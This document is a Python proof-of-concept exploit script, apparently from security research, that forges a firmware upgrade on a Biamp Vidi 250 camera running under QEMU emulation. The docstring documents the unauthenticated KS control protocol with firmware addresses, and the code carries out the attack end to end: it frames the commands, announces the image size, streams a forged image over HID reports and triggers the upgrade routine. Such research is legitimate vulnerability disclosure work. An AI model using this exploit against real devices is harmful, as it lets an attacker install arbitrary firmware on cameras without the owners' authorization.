#!/usr/bin/env python3
"""B08-17 — Biamp Vidi 250 (v1.4.0) unauthenticated KS-protocol firmware upgrade PoC (host side).

Talks to the vendor `/customer/ipcamera` running inside qemu-system-arm through the two QEMU
chardev sockets that stand in for the camera's control UART (/dev/ttyS3) and USB-HID gadget
(/dev/hidg0).  No credential, token or login is ever sent or required.

KSProtocal frame (KSProtocalParse 0x1292d8 / KSProtocalPackage 0x129404), fixed 64 bytes:
    [0:3]  AA BB CC  (request and reply)
    [3]    type      [4] cmd      [5] payload length (<= 0x38)      [6] reserved
    [7:7+len] payload
    [0x3f] checksum = (sum of bytes 0..0x3e) & 0xff      (KSProtocalCalcCheckSum 0x1294ca)

Upgrade sequence (dispatch table at 0x5e0e80; no authentication anywhere):
    type 0x20 cmd 0x06                          -> GetSoftVerCommandHandle (harmless query, used as probe)
    type 0x22 cmd 0x00  payload = u32 BE size    -> UpgradeGetFileSizeCommandHandle 0x129f20
                                                    (KSMalloc(size), replies 0x22/0x01 status 00)
    raw HID reports "BB 00 <chunk>" (512 bytes) -> UpgradeSaveData 0x129e0e (append chunk to the RAM buffer,
                                                    keeps an 8-bit sum of the image bytes)
    type 0x22 cmd 0x02  payload = that 8-bit sum -> UpgradeGetFileCompleteCommandHandle 0x12a03c
                                                    ("->start to update!", DEVManagerUpgrade(buf,size) 0xfeea4)

usage: ks_poc.py --ks <uart.sock> --hid <hid.sock> --image <forged.bin> --log <file>
                    [--phase full|data|complete|query] [--size-only] [--checksum 0xNN]
"""
import argparse, socket, struct, time


def frame(typ, cmd, payload=b'', reserved=0):
    assert len(payload) <= 0x38
    f = bytearray(64)
    f[0:3] = b'\xaa\xbb\xcc'
    f[3], f[4], f[5], f[6] = typ, cmd, len(payload), reserved
    f[7:7 + len(payload)] = payload
    f[0x3f] = sum(f[:0x3f]) & 0xff
    return bytes(f)


def hexs(b):
    return ' '.join('%02x' % c for c in b)


class Link:
    def __init__(self, path, log, name):
        self.s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.s.connect(path)
        self.s.settimeout(0.2)
        self.log = log
        self.name = name

    def pump(self, seconds=0.5):
        end = time.time() + seconds
        out = b''
        while time.time() < end:
            try:
                d = self.s.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not d:
                break
            out += d
        if out:
            self.log.write('[%s] << %s\n' % (self.name, hexs(out[:64]) + (' ... (%d bytes)' % len(out) if len(out) > 64 else '')))
            self.log.flush()
        return out

    def send(self, d, note=''):
        self.log.write('[%s] >> %s %s\n' % (self.name, hexs(d) if len(d) <= 64 else hexs(d[:16]) + ' ... (%d bytes)' % len(d), note))
        self.log.flush()
        self.s.sendall(d)

    def send_frame(self, typ, cmd, payload=b'', note=''):
        self.send(frame(typ, cmd, payload), note)


def transport_checksum(img):
    """8-bit sum the device accumulates in UpgradeSaveData over every delivered image byte"""
    return sum(img) & 0xff


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--ks', required=True)
    ap.add_argument('--hid', required=True)
    ap.add_argument('--image', required=True)
    ap.add_argument('--log', required=True)
    ap.add_argument('--phase', choices=['full', 'data', 'complete', 'query'], default='full')
    ap.add_argument('--size-only', action='store_true', help='no HID data: the RAM buffer stays zero-filled')
    ap.add_argument('--checksum', type=lambda x: int(x, 0), default=None, help='override the transport checksum byte')
    a = ap.parse_args()
    log = open(a.log, 'a')
    img = open(a.image, 'rb').read()
    ks = Link(a.ks, log, 'uart')
    ks.pump(0.5)

    # harmless query: GetSoftVer (type 0x20 cmd 0x06) — shows the control channel answers without any login
    if a.phase in ('full', 'data', 'query'):
        ks.send_frame(0x20, 0x06, note='GetSoftVer')
        r = ks.pump(1.5)
        log.write('[poc] GetSoftVer reply: %s\n' % hexs(r[:64]))

    # HID reports are "BB 00 <up to 510 image bytes>", zero padded to 512 bytes (one report = one read() in the
    # emulation, on real USB one interrupt OUT transfer). The announced size covers the padded length.
    assert b'\n' not in img, 'image must not contain 0x0a (line delimiter of the emulated HID link)'
    CH = 510
    chunks = [img[i:i + CH] for i in range(0, len(img), CH)] or [b'']
    padded = b''.join(c.ljust(CH, b'\x00') for c in chunks)

    if a.phase in ('full', 'data'):
        # upgrade step 1: announce image size -> device mallocs the RAM buffer (reply 0x22/0x01 status 00)
        ks.send_frame(0x22, 0x00, struct.pack('>I', len(padded)),
                      note='UpgradeGetFileSize size=%d (image %d bytes)' % (len(padded), len(img)))
        r = ks.pump(1.5)
        log.write('[poc] GetFileSize reply: %s\n' % hexs(r[:64]))
        if not a.size_only:
            # upgrade step 2: image content as raw HID reports -> UpgradeSaveData appends them to the RAM buffer
            hid = Link(a.hid, log, 'hid')
            for n, ch in enumerate(chunks):
                rep = (b'\xbb\x00' + ch).ljust(512, b'\x00') + b'\n'
                hid.send(rep, note='HID report %d/%d (BB 00 + %d image bytes)' % (n + 1, len(chunks), len(ch)))
                time.sleep(0.15)
            hid.pump(1.0)

    if a.phase in ('full', 'complete'):
        # upgrade step 3: "file complete". payload = running 8-bit sum of every image byte delivered in step 2
        # (accumulated by UpgradeSaveData, compared at 0x12a04e -> otherwise "checksum error").
        ck = 0 if a.size_only else transport_checksum(padded)
        if a.checksum is not None:
            ck = a.checksum
        ks.send_frame(0x22, 0x02, bytes([ck]),
                      note='UpgradeGetFileComplete (transport checksum 0x%02x) -> DEVManagerUpgrade' % ck)
        r = ks.pump(10.0)
        log.write('[poc] FileComplete reply: %s\n' % hexs(r[:64]))
        ks.pump(3.0)
    log.write('[poc] done (phase %s)\n' % a.phase)


if __name__ == '__main__':
    main()
